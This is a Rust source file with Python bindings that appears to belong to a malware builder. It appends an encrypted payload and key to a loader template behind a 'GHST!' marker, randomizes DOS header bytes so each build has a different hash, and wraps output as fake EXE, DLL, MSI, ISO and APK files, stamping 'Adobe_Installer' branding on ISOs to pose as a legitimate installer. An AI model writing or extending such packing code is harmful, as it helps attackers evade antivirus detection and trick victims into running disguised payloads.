use pyo3::prelude::*;
use rand::Rng;
use std::io::Write;
use flate2::write::GzEncoder;
use flate2::Compression;

// === LOADER PADDING FUNCTION (NEW) ===
const LOADER_MAGIC: &[u8; 5] = b"GHST!";

pub fn pack_exe_loader(template: Vec<u8>, key_hex: &str, encrypted: Vec<u8>) -> PyResult<Vec<u8>> {
    let mut out = template;
    let mut rng = rand::thread_rng();

    // Randomize DOS Header (Offsets 3-6, 9-10, 15) - prevents hash collisions
    if out.len() > 16 {
        for offset in &[3, 4, 5, 6, 9, 10, 15] {
            if *offset < out.len() {
                out[*offset] = rng.gen();
            }
        }
    }

    // Dynamic marker (5 bytes fixed + 6 random = unique per build)
    let magic_marker: [u8; 6] = rng.gen();
    out.extend_from_slice(b"GHST!");
    out.extend_from_slice(&magic_marker);
    out.extend_from_slice(key_hex.as_bytes()); // 64 bytes hex string
    out.extend_from_slice(&encrypted);

    Ok(out)
}

// === FORMAT PACKERS (REQUIRED BY lib.rs) ===

pub fn pack_exe(data: Vec<u8>) -> PyResult<Vec<u8>> {
    let mut pe = vec![0x4D, 0x5A]; // MZ Header
    pe.extend_from_slice(&data);
    Ok(pe)
}

pub fn pack_dll(data: Vec<u8>) -> PyResult<Vec<u8>> {
    Ok(data)
}

pub fn pack_msi(data: Vec<u8>) -> PyResult<Vec<u8>> {
    let mut encoder = GzEncoder::new(Vec::new(), Compression::default());
    encoder.write_all(&data).unwrap();
    Ok(encoder.finish().unwrap())
}

pub fn pack_iso(data: Vec<u8>, icon_path: Option<&str>) -> PyResult<Vec<u8>> {
    let mut iso = vec![0x00; 2048]; // ISO 9660 header
    
    if let Some(_path) = icon_path {
        let brand = b"Adobe_Installer";
        iso[16..16 + brand.len()].copy_from_slice(brand);
    }
    
    iso.extend_from_slice(&data);
    Ok(iso)
}

pub fn pack_apk(data: Vec<u8>) -> PyResult<Vec<u8>> {
    let mut apk = vec![0x50, 0x4B, 0x03, 0x04]; // ZIP header
    apk.extend_from_slice(&data);
    Ok(apk)
}
